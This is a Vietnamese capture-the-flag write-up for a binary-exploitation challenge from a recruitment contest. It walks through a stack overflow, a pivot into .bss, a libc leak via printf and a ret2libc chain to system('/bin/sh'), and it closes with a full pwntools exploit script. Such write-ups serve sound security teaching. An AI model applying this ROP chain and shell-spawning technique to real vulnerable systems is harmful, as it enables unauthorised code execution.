# Tran bo dem---Write-up-----KCSC Recruitment 2027
Hướng dẫn cách giải bài Tran bo dem cho anh em mới chơi pwnable.

**Author:** Nguyễn Cao Nhân aka Nhân Sigma

**Category:** Binary Exploitation

**Date:** 22/12/2026

## 1. Mục tiêu

Bài này y chang bài TIỆM HOA QUẢ NHỎ CỦA HNAI, nhưng mỗi tội là cái chỗ **BOF** kia thì nó nhỏ quá nên tác giả cho sẵn 1 chỗ chỗ khác trên `.bss` siêu to để anh em mình thỏa sức sáng tạo

```C
void __cdecl submit_application()
{
  char note[64]; // [rsp+0h] [rbp-50h] BYREF
  int c; // [rsp+4Ch] [rbp-4h]

  if ( require_registration() )
  {
    if ( submission_used )
    {
      say("Application already submitted.\n");
    }
    else
    {
      submission_used = 1;
      say("Submission note> ");
      do
        c = getchar();
      while ( c != 10 && c != -1 );
      read(0, note, 0x80uLL);          // BOF
      say("Application submitted for review.\n");
    }
  }
}
```

Đây là vùng `.bss`

```C
void __cdecl import_review()
{
  if ( require_registration() )
  {
    say("Raw review batch> ");
    read_exact(review_records, 0x200uLL);
    say("Review batch imported.\n");
  }
}
```

Rồi giờ phân tích xem bài này cho ta cái gì. Đầu tiên là có `pop rdi` và `pop rbp` ok 2 cái này là dư rồi. Giờ bắt tay vô cooking thôi 🔥.

## 2. Cách thực thi

Bài này không có `puts()` nhưng không sao, có `printf()` cũng được. Cách setup nó cũng y chang `puts()` nhưng khó chiều hơn tí tại phải aligned nữa. Sau khi có được **Libc** thì ta sẽ quay lại `submit_application()`. Chúng ta sẽ nhảy thẳng qua tới khúc `read` luôn để tránh bị bypass do `if ( submission_used )`

<img width="727" height="280" alt="image" src="https://github.com/user-attachments/assets/60bde366-7ba3-4f12-a170-7eafd13bcaa2" />

Nhưng mà như vậy nhiều quá **BOF** kia sao mà đủ ghi vào ? Không sao chúng ta có 1 vùng `.bss` siêu to khủng lồ tác giả cho mà, mình sẽ setup trước để khi có **Libc** xong sẽ nhảy vào

```Python
pop_rdi         = 0x401186
pop_rbp         = 0x40116d
ret             = 0x40101a
read            = 0x4015d0
submission_used = 0x4042e8

payload = p64(pop_rbp) + p64(0x404b90)
payload += p64(read)
payload = payload.ljust(512, b'\x00')        // Bắt buộc phải đủ 0x200 byte
```

Mình cần ghi vào 1 vùng nào đó có `rwp` đủ lớn để khi chạy `system` thì ở dưới đó sẽ dư cho thằng `system` càn quét.

Giờ thì trước tiên để gọi được thằng `printf@plt` thì ta cần phải xài nó 1 lần đã bởi vì khi mới biên dịch thì nó chưa trỏ vào **Libc** nên sẽ bị lỗi, ta cần thực thi nó trước để nó trỏ vào **Libc** thì mới xài được. Đây cũng là 1 cách giải khác mang tên **Ret2dlResolve** nhưng mà mình chưa học nên không xài 🐧.

Rồi giờ ta sẽ setup RIP như sau

```Python
target_addr = 0x404078

payload = b'A' * 80
payload += p64(target_addr)
payload += p64(ret)
payload += p64(pop_rdi) + p64(e.got['write'])
payload += p64(e.plt['printf'])
payload += p64(0x4011b5)

p.sendlineafter(b'choice> ', b'4')

p.sendafter(b'> ', payload)
```

<img width="1142" height="211" alt="image" src="https://github.com/user-attachments/assets/11070c23-c8aa-44eb-a453-29e043d30843" />

Khi có **Libc** thì mình sẽ nhảy ngay vào payload đã setup sẵn ở `0x404080`

<img width="1252" height="162" alt="image" src="https://github.com/user-attachments/assets/da240aaa-e837-48a7-92f0-f616e06e1ff4" />

Sau khi nhảy vô đó thì mình sẽ ghi tiếp payload cuối cùng

```Python
p.recvuntil(b'Application submitted for review.\n')
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - libc.symbols['write']
log.success(f'Libc Base : {hex(libc.address)}')

p.send(b'\x00' * 0x50 + p64(libc.address + 0x205d40) + p64(pop_rdi) + p64(next(libc.search(b'/bin/sh'))) + p64(ret) + p64(libc.symbols['system']))
```

<img width="921" height="177" alt="image" src="https://github.com/user-attachments/assets/d2ea3a2f-1e35-4313-9a02-4083aa1b5a3b" />

Vậy là xong thêm 1 bài medium. Khi nào mình học **Ret2dlResolve** thì tự khắc bài này nhảy xuống thành easy thôi 🐧.

## 3. Exploit

```Python
from pwn import *

e = ELF("chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = e

p = process('./chall_patched')
# p = remote('62.171.183.36', 30019)

p.sendlineafter(b'choice> ', b'1')
p.sendlineafter(b'> ', b'A')
p.sendlineafter(b'> ', b'A')
p.sendlineafter(b'> ', b'1')

pop_rdi         = 0x401186
pop_rbp         = 0x40116d
ret             = 0x40101a
read            = 0x4015d0
submission_used = 0x4042e8

payload = p64(pop_rbp) + p64(0x404b90)
payload += p64(read)
payload = payload.ljust(512, b'\x00')

p.sendlineafter(b'choice> ', b'2')
p.sendafter(b'> ', payload)

p.sendlineafter(b'choice> ', b'3')

target_addr = 0x404078

payload = b'A' * 80
payload += p64(target_addr)
payload += p64(ret)
payload += p64(pop_rdi) + p64(e.got['write'])
payload += p64(e.plt['printf'])
payload += p64(0x4011b5)

p.sendlineafter(b'choice> ', b'4')

p.sendafter(b'> ', payload)

p.recvuntil(b'Application submitted for review.\n')
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - libc.symbols['write']
log.success(f'Libc Base : {hex(libc.address)}')

p.send(b'\x00' * 0x50 + p64(libc.address + 0x205d40) + p64(pop_rdi) + p64(next(libc.search(b'/bin/sh'))) + p64(ret) + p64(libc.symbols['system']))

p.interactive()
```
